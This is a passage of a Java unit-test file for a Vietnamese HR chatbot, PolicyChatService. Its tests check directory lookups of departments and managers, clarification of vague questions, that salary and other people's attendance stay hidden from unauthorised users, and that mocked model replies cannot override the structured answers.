        assertTrue(resPayroll1.getReply().contains("Trần Thị Mai"), "Phải hiển thị Trưởng bộ phận Trần Thị Mai: " + resPayroll1.getReply());
        assertTrue(resPayroll1.getReply().contains("chief.accountant@demo.local"));
        assertFalse(resPayroll1.getReply().contains("Hoàng Trưởng Phòng"), "Không được trả về nhầm Trưởng phòng của người hỏi");

        // 3. Hỏi "bạn có thể cho tôi thông tin của bộ phận phụ trách về lương không ?" -> Phải ra Phòng Kế toán - Tài chính
        ChatResponse resPayroll2 = chatService.chat(ChatRequest.builder().message("bạn có thể cho tôi thông tin của bộ phận phụ trách về lương không ?").build());
        assertTrue(resPayroll2.getReply().contains("Phòng Kế toán - Tài chính"));
        assertTrue(resPayroll2.getReply().contains("Trần Thị Mai"));
        assertTrue(resPayroll2.getReply().contains("tính toán bảng lương"));

        // 4. Hỏi "cho tôi xin thông tin phòng nhân sự" -> Phải ra Phòng Nhân sự (Phạm Giám Đốc, Lê Văn C)
        ChatResponse resHr = chatService.chat(ChatRequest.builder().message("cho tôi xin thông tin phòng nhân sự").build());
        assertTrue(resHr.getReply().contains("Phòng Nhân sự"));
        assertTrue(resHr.getReply().contains("Quản trị nhân lực, chấm công và chế độ phúc lợi"));
        assertTrue(resHr.getReply().contains("Phạm Giám Đốc"));
        assertTrue(resHr.getReply().contains("Lê Văn C"));
        assertFalse(resHr.getReply().contains("Hoàng Trưởng Phòng"));
    }

    @Test
    void publicDepartmentDirectoryMustNotBeOverriddenByModel() {
        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(userNguyenVanA);
        PolicyEmbeddingService embeddingService = Mockito.mock(PolicyEmbeddingService.class);
        PolicyRepository policyRepository = Mockito.mock(PolicyRepository.class);
        com.attendance.module.chatbot.service.client.GeminiChatClient model =
                Mockito.mock(com.attendance.module.chatbot.service.client.GeminiChatClient.class);
        when(model.isAvailable()).thenReturn(true);
        when(model.generateResponse(anyString(), anyString()))
                .thenReturn("Hệ thống chưa có Phòng Nhân sự. Hãy liên hệ quản lý trực tiếp.");

        PolicyChatService chatService = new PolicyChatService(
                embeddingService, model, policyRepository, authService,
                new UserPersonalContextService(attendanceRepository, annualLeaveService),
                null, List.of(), new SecurityPrivacyInterceptor(), executor);

        ChatResponse response = chatService.chat(ChatRequest.builder()
                .message("cho tôi xin thông tin phòng nhân sự").build());
        assertTrue(response.getReply().contains("Phòng Nhân sự"));
        assertTrue(response.getReply().contains("Lê Văn C"), response.getReply());
        assertFalse(response.getReply().contains("chưa có Phòng Nhân sự"), response.getReply());
    }

    @Test
    void branchManagerAndCeoMustBeResolvedIndependently() {
        hqBranch.setManager(directorUser);
        directorUser.setJobTitle("Giám đốc Chi nhánh");
        var result = executor.execute("cho tôi xin thông tin Tổng giám đốc hoặc giám đốc chi nhánh của tôi", userNguyenVanA);
        assertTrue(result.plan().projections().stream().anyMatch(p -> p.attribute() == AttributeKey.BRANCH_MANAGER), result.plan().toString());
        assertTrue(result.plan().projections().stream().anyMatch(p -> p.attribute() == AttributeKey.COMPANY_CEO), result.plan().toString());
        assertTrue(result.renderedAnswer().contains("Phạm Giám Đốc"), result.renderedAnswer());
        assertTrue(result.renderedAnswer().contains("director@congty.com"), result.renderedAnswer());
        assertTrue(result.renderedAnswer().contains("chưa có bản ghi xác định **Tổng giám đốc**"), result.renderedAnswer());
        assertFalse(result.renderedAnswer().contains("Hoàng Trưởng Phòng"), result.renderedAnswer());

        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(userNguyenVanA);
        com.attendance.module.chatbot.service.client.GeminiChatClient model =
                Mockito.mock(com.attendance.module.chatbot.service.client.GeminiChatClient.class);
        when(model.isAvailable()).thenReturn(true);
        when(model.generateResponse(anyString(), anyString())).thenReturn("Không có thông tin lãnh đạo nào.");
        PolicyChatService chatService = new PolicyChatService(
                Mockito.mock(PolicyEmbeddingService.class), model, Mockito.mock(PolicyRepository.class), authService,
                new UserPersonalContextService(attendanceRepository, annualLeaveService),
                null, List.of(), new SecurityPrivacyInterceptor(), executor);
        ChatResponse response = chatService.chat(ChatRequest.builder()
                .message("cho tôi xin thông tin Tổng giám đốc hoặc giám đốc chi nhánh của tôi").build());
        assertTrue(response.getReply().contains("director@congty.com"), response.getReply());
        assertFalse(response.getReply().contains("Không có thông tin lãnh đạo nào"), response.getReply());
    }

    @Test
    void branchDirectorUsesAssignedBranchRelationAndNeverDepartmentManager() {
        StructuredQueryPlan plan = new StructuredQueryPlan("Giám đốc chi nhánh của tôi là ai?",
                new SubjectPipeline(SeedSpec.self(), List.of(RelationOp.BRANCH, RelationOp.BRANCH_MANAGER)),
                null, List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));

        var missing = executor.execute(plan, userNguyenVanA);
        assertTrue(missing.renderedAnswer().contains("chưa có bản ghi xác định giám đốc chi nhánh"), missing.renderedAnswer());
        assertFalse(missing.renderedAnswer().contains("Hoàng Trưởng Phòng"), missing.renderedAnswer());

        managerTech.setJobTitle("Trưởng phòng");
        hqBranch.setManager(managerTech);
        var conflicting = executor.execute(plan, userNguyenVanA);
        assertEquals(QueryPlanExecutor.ResolutionStatus.DATA_CONFLICT, conflicting.status());
        assertFalse(conflicting.renderedAnswer().contains("Hoàng Trưởng Phòng"), conflicting.renderedAnswer());
        StructuredQueryPlan mixed = new StructuredQueryPlan("Tổng giám đốc hoặc giám đốc chi nhánh của tôi?",
                SubjectPipeline.self(), null,
                List.of(ProjectionClause.ask(AttributeKey.COMPANY_CEO),
                        ProjectionClause.ask(AttributeKey.BRANCH_MANAGER)));
        var mixedConflict = executor.execute(mixed, userNguyenVanA);
        assertTrue(mixedConflict.renderedAnswer().contains("chức danh không khớp"), mixedConflict.renderedAnswer());
        assertFalse(mixedConflict.renderedAnswer().contains("Hoàng Trưởng Phòng"), mixedConflict.renderedAnswer());

        hqBranch.setManager(directorUser);
        directorUser.setJobTitle("Giám đốc Chi nhánh");
        var assigned = executor.execute(plan, userNguyenVanA);
        assertTrue(assigned.renderedAnswer().contains("Phạm Giám Đốc"), assigned.renderedAnswer());
        assertTrue(assigned.renderedAnswer().contains("director@congty.com"), assigned.renderedAnswer());
        assertFalse(assigned.renderedAnswer().contains("Hoàng Trưởng Phòng"), assigned.renderedAnswer());
    }

    @Test
    void companyCeoRequiresCanonicalTitleCode() {
        hqBranch.setManager(directorUser);
        directorUser.setJobTitle("Giám đốc Chi nhánh");
        var plan = new StructuredQueryPlan("Tổng giám đốc của công ty là ai",
                new SubjectPipeline(SeedSpec.allTenant(), List.of()), null,
                List.of(new ProjectionClause(AttributeKey.COMPANY_CEO, QueryOp.ASK, null, null)));
        var absent = executor.execute(plan, userNguyenVanA);
        assertTrue(absent.renderedAnswer().contains("chưa có bản ghi xác định **Tổng giám đốc**"));
        assertFalse(absent.renderedAnswer().contains("Phạm Giám Đốc"));

        directorUser.setJobTitleEntity(com.attendance.module.auth.model.JobTitle.builder()
                .titleCode("CEO").titleName("Tổng Giám đốc").build());
        when(userRepository.findByJobTitleEntity_TitleCodeIgnoreCase("CEO")).thenReturn(List.of(directorUser));
        var present = executor.execute(plan, userNguyenVanA);
        assertTrue(present.renderedAnswer().contains("Phạm Giám Đốc"), present.renderedAnswer());
        assertTrue(present.renderedAnswer().contains("director@congty.com"), present.renderedAnswer());
    }

    @Test
    void publicLeaderFollowUpMustNotAnswerWithTheQuestionersAttendance() {
        hqBranch.setBranchCode("TSC");
        hqBranch.setBranchName("Trụ sở chính");
        directorUser.setJobTitleEntity(com.attendance.module.auth.model.JobTitle.builder()
                .titleCode("CEO").titleName("Tổng Giám đốc").build());
        when(userRepository.findByJobTitleEntity_TitleCodeIgnoreCase("CEO")).thenReturn(List.of(directorUser));
        executor.getConversationEntityMemory().clearAll();

        var leader = executor.execute("Tổng giám đốc của công ty là ai", userNguyenVanA);
        assertTrue(leader.renderedAnswer().contains("Phạm Giám Đốc"), leader.renderedAnswer());

        var attendance = executor.execute("người này hôm nay đã checkin chưa", userNguyenVanA);
        assertEquals(SeedType.CONTEXT_USER, attendance.plan().subjectPipeline().seed().type());
        assertEquals(AttributeKey.CHECKIN_TIME, attendance.plan().projections().get(0).attribute());
        assertEquals(Set.of(directorUser.getId()), attendance.candidateUserIds());
        assertFalse(attendance.renderedAnswer().contains("bạn chưa chấm công"), attendance.renderedAnswer());
    }

    @Test
    void modelMustNotReplaceProtectedContextUserAnswerWithSelfAttendance() {
        directorUser.setJobTitleEntity(com.attendance.module.auth.model.JobTitle.builder()
                .titleCode("CEO").titleName("Tổng Giám đốc").build());
        when(userRepository.findByJobTitleEntity_TitleCodeIgnoreCase("CEO")).thenReturn(List.of(directorUser));
        PolicyRepository policyRepo = Mockito.mock(PolicyRepository.class);
        when(policyRepo.findAllByIsActiveTrueOrderByUpdatedAtDesc()).thenReturn(List.of());

        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(userNguyenVanA);
        PolicyEmbeddingService embeddingService = Mockito.mock(PolicyEmbeddingService.class);
        when(embeddingService.searchRelevantChunks(anyString(), anySet(), anyInt(), anyDouble()))
                .thenReturn(List.of());
        com.attendance.module.chatbot.service.client.GeminiChatClient model =
                Mockito.mock(com.attendance.module.chatbot.service.client.GeminiChatClient.class);
        when(model.isAvailable()).thenReturn(true);
        when(model.generateResponse(anyString(), anyString())).thenReturn("Hôm nay bạn chưa chấm công.");
        PolicyChatService service = new PolicyChatService(embeddingService, model, policyRepo,
                authService, new UserPersonalContextService(attendanceRepository, annualLeaveService),
                null, Collections.emptyList(), new SecurityPrivacyInterceptor(), executor);

        ChatRequest first = new ChatRequest();
        first.setMessage("Tổng giám đốc của công ty là ai");
        assertTrue(service.chat(first).getReply().contains("Phạm Giám Đốc"));
        ChatRequest second = new ChatRequest();
        second.setMessage("người này hôm nay đã checkin chưa");
        String reply = service.chat(second).getReply();
        assertTrue(reply.contains("Phạm Giám Đốc"), reply);
        assertTrue(reply.contains("không có quyền"), reply);
        assertFalse(reply.contains("bạn chưa chấm công"), reply);
    }


    @Test
    void publicDirectoryCrossDepartmentDoesNotUnlockProtectedSalary() {
        userLeVanC.setJobTitle("Chuyên viên Nhân sự");
        var publicResult = executor.execute("chức danh của Lê Văn C", userNguyenVanA);
        assertTrue(publicResult.renderedAnswer().contains("Chuyên viên Nhân sự"), publicResult.renderedAnswer());
        assertTrue(publicResult.renderedAnswer().contains("levanc@congty.com"), publicResult.renderedAnswer());

        var privateResult = executor.execute("lương của Lê Văn C", userNguyenVanA);
        assertTrue(privateResult.renderedAnswer().contains("không có quyền"), privateResult.renderedAnswer());
        assertFalse(privateResult.renderedAnswer().contains("35.000.000"), privateResult.renderedAnswer());
    }

    @Test
    void hrCodeAliasReturnsDepartmentDirectoryEvenWhenModelRequestsList() {
        String question = "tôi muốn xin thông tin về bộ phận hr";
        var offline = executor.execute(question, userNguyenVanA);
        assertTrue(offline.renderedAnswer().contains("Phòng Nhân sự"), offline.renderedAnswer());
        assertFalse(offline.renderedAnswer().contains("Không tìm thấy nhân sự nào"), offline.renderedAnswer());

        var modelPlan = new StructuredQueryPlan(question,
                new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "HR"), List.of()), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.LIST, null, null)));
        var modelResult = executor.execute(modelPlan, userNguyenVanA);
        assertTrue(modelResult.renderedAnswer().contains("Phòng Nhân sự"), modelResult.renderedAnswer());
        assertTrue(modelResult.renderedAnswer().contains("Lê Văn C"), modelResult.renderedAnswer());
        assertFalse(modelResult.renderedAnswer().contains("Không tìm thấy nhân sự nào"), modelResult.renderedAnswer());

        var membersPlan = new StructuredQueryPlan("danh sách nhân viên phòng HR",
                new SubjectPipeline(new SeedSpec(SeedType.NAMED_DEPARTMENT, "HR"), List.of(RelationOp.MEMBERS)), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.LIST, null, null)));
        var membersResult = executor.execute(membersPlan, userNguyenVanA);
        assertTrue(membersResult.renderedAnswer().contains("Tìm thấy **1** nhân sự"), membersResult.renderedAnswer());
        assertTrue(membersResult.renderedAnswer().contains("Lê Văn C"), membersResult.renderedAnswer());
    }

    @Test
    void repeatedPublicProjectionsRenderOneManagerProfileWithoutSelfManager() {
        var plan = new StructuredQueryPlan("cho t xin thông tin của trưởng phòng của tôi",
                new SubjectPipeline(SeedSpec.self(), List.of(RelationOp.MANAGER)), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null),
                        new ProjectionClause(AttributeKey.USER_EMAIL, QueryOp.ASK, null, null),
                        new ProjectionClause(AttributeKey.JOB_TITLE, QueryOp.ASK, null, null),
                        new ProjectionClause(AttributeKey.DEPARTMENT_NAME, QueryOp.ASK, null, null)));
        var result = executor.execute(plan, userNguyenVanA);
        String heading = "Thông tin danh bạ công vụ của **Hoàng Trưởng Phòng**";
        assertEquals(1, result.renderedAnswer().split(Pattern.quote(heading), -1).length - 1,
                result.renderedAnswer());
        assertFalse(result.renderedAnswer().contains("**Quản lý trực tiếp:** Hoàng Trưởng Phòng"),
                result.renderedAnswer());
    }

    @Test
    void existingDepartmentWithoutMembersStillReturnsDepartmentInfo() {
        when(userRepository.findAll()).thenReturn(List.of(directorUser, managerTech, userNguyenVanA, userTranThiB));
        var plan = new StructuredQueryPlan("thông tin bộ phận hr",
                new SubjectPipeline(SeedSpec.namedDepartment("HR"), List.of()), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.LIST, null, null)));
        var result = executor.execute(plan, userNguyenVanA);
        assertTrue(result.renderedAnswer().contains("Phòng Nhân sự"), result.renderedAnswer());
        assertFalse(result.renderedAnswer().contains("Không tìm thấy nhân sự nào"), result.renderedAnswer());
    }

    @Test
    void directoryProjectionSubsetsRenderEachPersonOnce() {
        List<AttributeKey> publicFields = List.of(AttributeKey.USER_FULL_NAME, AttributeKey.USER_EMAIL,
                AttributeKey.JOB_TITLE, AttributeKey.DEPARTMENT_NAME, AttributeKey.BRANCH_NAME);
        String heading = "Thông tin danh bạ công vụ của **Hoàng Trưởng Phòng**";
        for (int mask = 1; mask < (1 << publicFields.size()); mask++) {
            List<ProjectionClause> projections = new ArrayList<>();
            for (int i = 0; i < publicFields.size(); i++) {
                if ((mask & (1 << i)) != 0) {
                    projections.add(new ProjectionClause(publicFields.get(i), QueryOp.ASK, null, null));
                }
            }
            var plan = new StructuredQueryPlan("thông tin trưởng phòng của tôi",
                    SubjectPipeline.of(SeedSpec.self(), RelationOp.MANAGER), null, projections);
            String answer = executor.execute(plan, userNguyenVanA).renderedAnswer();
            assertEquals(1, answer.split(Pattern.quote(heading), -1).length - 1,
                    "mask=" + mask + ": " + answer);
        }
    }

    @Test
    void directoryQueryClarifiesMissingOrMultipleSubjects() {
        String naturalLanguage = executor.execute("có thể cho t xin thông tin của lãnh đạo đơn vị không", userNguyenVanA)
                .renderedAnswer();
        assertTrue(naturalLanguage.contains("Vui lòng nêu") || naturalLanguage.contains("Bạn muốn"),
                naturalLanguage);

        var vague = new StructuredQueryPlan("cho tôi thông tin lãnh đạo đơn vị",
                SubjectPipeline.of(SeedSpec.contextDepartment(), RelationOp.MANAGER), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        assertTrue(executor.execute(vague, userNguyenVanA).renderedAnswer().contains("Vui lòng nêu rõ đơn vị"));

        var unspecifiedManager = new StructuredQueryPlan("cho t xin thông tin trưởng phòng",
                SubjectPipeline.of(SeedSpec.self(), RelationOp.MANAGER), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        assertTrue(executor.execute(unspecifiedManager, userNguyenVanA).renderedAnswer().contains("Vui lòng nêu rõ đơn vị"));

        Department anotherHr = Department.builder().id(2001L).departmentName("Phòng Nhân sự miền Nam")
                .domain("HR").branch(hqBranch).build();
        when(departmentRepository.findAll()).thenReturn(List.of(techDept, hrDept, anotherHr));
        var ambiguousAlias = new StructuredQueryPlan("thông tin bộ phận HR",
                SubjectPipeline.of(SeedSpec.namedDepartment("HR")), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        assertTrue(executor.execute(ambiguousAlias, userNguyenVanA).renderedAnswer()
                .contains("Có nhiều phòng ban cùng khớp"));
    }

    @Test
    void modelCannotOverrideRequiredClarification() {
        AuthenticatedUserService authService = Mockito.mock(AuthenticatedUserService.class);
        when(authService.getCurrentUser()).thenReturn(userNguyenVanA);
        com.attendance.module.chatbot.service.client.GeminiChatClient model =
                Mockito.mock(com.attendance.module.chatbot.service.client.GeminiChatClient.class);
        when(model.isAvailable()).thenReturn(true);
        when(model.generateResponse(anyString(), anyString())).thenReturn("Lãnh đạo đơn vị là Lê Văn C.");
        PolicyChatService chatService = new PolicyChatService(
                Mockito.mock(PolicyEmbeddingService.class), model, Mockito.mock(PolicyRepository.class), authService,
                new UserPersonalContextService(attendanceRepository, annualLeaveService),
                null, List.of(), new SecurityPrivacyInterceptor(), executor);
        ChatResponse response = chatService.chat(ChatRequest.builder()
                .message("có thể cho t xin thông tin của lãnh đạo đơn vị không").build());
        assertTrue(response.getReply().contains("Vui lòng nêu") || response.getReply().contains("Bạn muốn"),
                response.getReply());
        assertFalse(response.getReply().contains("Lê Văn C"), response.getReply());
        Mockito.verify(model, Mockito.never()).generateResponse(anyString(), anyString());
    }

    @Test
    void explicitContextReferencesUsePreviousDepartmentButNeverGuessImplicitContext() {
        executor.execute("thông tin phòng nhân sự", userNguyenVanA);
        var explicit = new StructuredQueryPlan("người phụ trách phòng đó",
                SubjectPipeline.of(SeedSpec.contextDepartment(), RelationOp.MANAGER), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        assertTrue(executor.execute(explicit, userNguyenVanA).renderedAnswer().contains("Phạm Giám Đốc"));

        var implicit = new StructuredQueryPlan("lãnh đạo đơn vị",
                SubjectPipeline.of(SeedSpec.contextDepartment(), RelationOp.MANAGER), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        assertTrue(executor.execute(implicit, userNguyenVanA).renderedAnswer().contains("Vui lòng nêu rõ đơn vị"));
    }

    @Test
    void conflictingManagerRecordsAreReportedWithoutSelfReference() {
        var selfManager = new StructuredQueryPlan("quản lý của Hoàng Trưởng Phòng",
                SubjectPipeline.of(SeedSpec.namedUser("Hoàng Trưởng Phòng"), RelationOp.MANAGER), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        assertTrue(executor.execute(selfManager, userNguyenVanA).renderedAnswer()
                .contains("quản lý của chính mình"));

        hqBranch.setManager(managerTech);
        var ownProfile = new StructuredQueryPlan("thông tin Hoàng Trưởng Phòng",
                SubjectPipeline.of(SeedSpec.namedUser("Hoàng Trưởng Phòng")), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null)));
        String profile = executor.execute(ownProfile, userNguyenVanA).renderedAnswer();
        assertFalse(profile.contains("**Quản lý trực tiếp:** Hoàng Trưởng Phòng"));
        assertFalse(profile.contains("**Người phụ trách chi nhánh:** Hoàng Trưởng Phòng"));

        var staffTitle = com.attendance.module.auth.model.JobTitle.builder()
                .titleCode("OFFICIAL_STAFF").titleName("Nhân viên").defaultRole("ROLE_STAFF").build();
        userLeVanC.setJobTitleEntity(staffTitle);
        hrDept.setManager(userLeVanC);
        String department = executor.execute("thông tin phòng nhân sự", userNguyenVanA).renderedAnswer();
        assertTrue(department.contains("cần xác minh dữ liệu tổ chức"), department);
        assertFalse(department.contains("**Trưởng bộ phận:** Lê Văn C"), department);
    }

    @Test
    void branchCodeAndDepartmentCodeResolveToCanonicalEntities() {
        hqBranch.setBranchCode("HN");
        hrDept.setDepartmentCode("NS");
        var branchPlan = compiler.compile("thông tin chi nhánh HN", userNguyenVanA);
        assertEquals(SeedType.NAMED_BRANCH, branchPlan.subjectPipeline().seed().type());
        assertEquals(Set.of(EntityRef.branch(hqBranch.getId(), hqBranch.getBranchName())),
                resolver.resolve(branchPlan.subjectPipeline(), userNguyenVanA).initialSeedEntities());

        var departmentPlan = compiler.compile("thông tin bộ phận NS", userNguyenVanA);
        assertEquals(SeedType.NAMED_DEPARTMENT, departmentPlan.subjectPipeline().seed().type());
        assertEquals(Set.of(EntityRef.department(hrDept.getId(), hrDept.getDepartmentName())),
                resolver.resolve(departmentPlan.subjectPipeline(), userNguyenVanA).initialSeedEntities());
    }

    @Test
    void usersAssignedBranchTakesPrecedenceOverDepartmentDefaultBranch() {
        Branch assignedBranch = Branch.builder().id(101L).branchName("Chi nhánh Đà Nẵng").build();
        userNguyenVanA.setBranch(assignedBranch);
        when(userRepository.findById(userNguyenVanA.getId())).thenReturn(Optional.of(userNguyenVanA));

        var branchPlan = new StructuredQueryPlan("chi nhánh của Nguyễn Văn A",
                SubjectPipeline.of(SeedSpec.namedUser("Nguyễn Văn A"), RelationOp.BRANCH), null,
                List.of(new ProjectionClause(AttributeKey.BRANCH_NAME, QueryOp.ASK, null, null)));

        assertEquals("Chi nhánh Đà Nẵng",
                dataProvider.getAttributeValue(userNguyenVanA.getId(), AttributeKey.BRANCH_NAME, null));
        assertEquals(Set.of(EntityRef.branch(assignedBranch.getId(), assignedBranch.getBranchName())),
                resolver.resolve(branchPlan.subjectPipeline(), userNguyenVanA).finalEntities());
    }

    @Test
    void mixedPublicAndProtectedProjectionsNeverDuplicatePublicProfileOrExposeSalary() {
        var plan = new StructuredQueryPlan("tên, email và lương của Lê Văn C",
                SubjectPipeline.of(SeedSpec.namedUser("Lê Văn C")), null,
                List.of(new ProjectionClause(AttributeKey.USER_FULL_NAME, QueryOp.ASK, null, null),
                        new ProjectionClause(AttributeKey.USER_EMAIL, QueryOp.ASK, null, null),
                        new ProjectionClause(AttributeKey.BASE_SALARY, QueryOp.ASK, null, null)));
        String answer = executor.execute(plan, userNguyenVanA).renderedAnswer();
        assertEquals(1, answer.split(Pattern.quote("Thông tin danh bạ công vụ của **Lê Văn C**"), -1).length - 1,
                answer);
        assertTrue(answer.contains("không có quyền"), answer);
        assertFalse(answer.contains("35.000.000"), answer);
    }
}

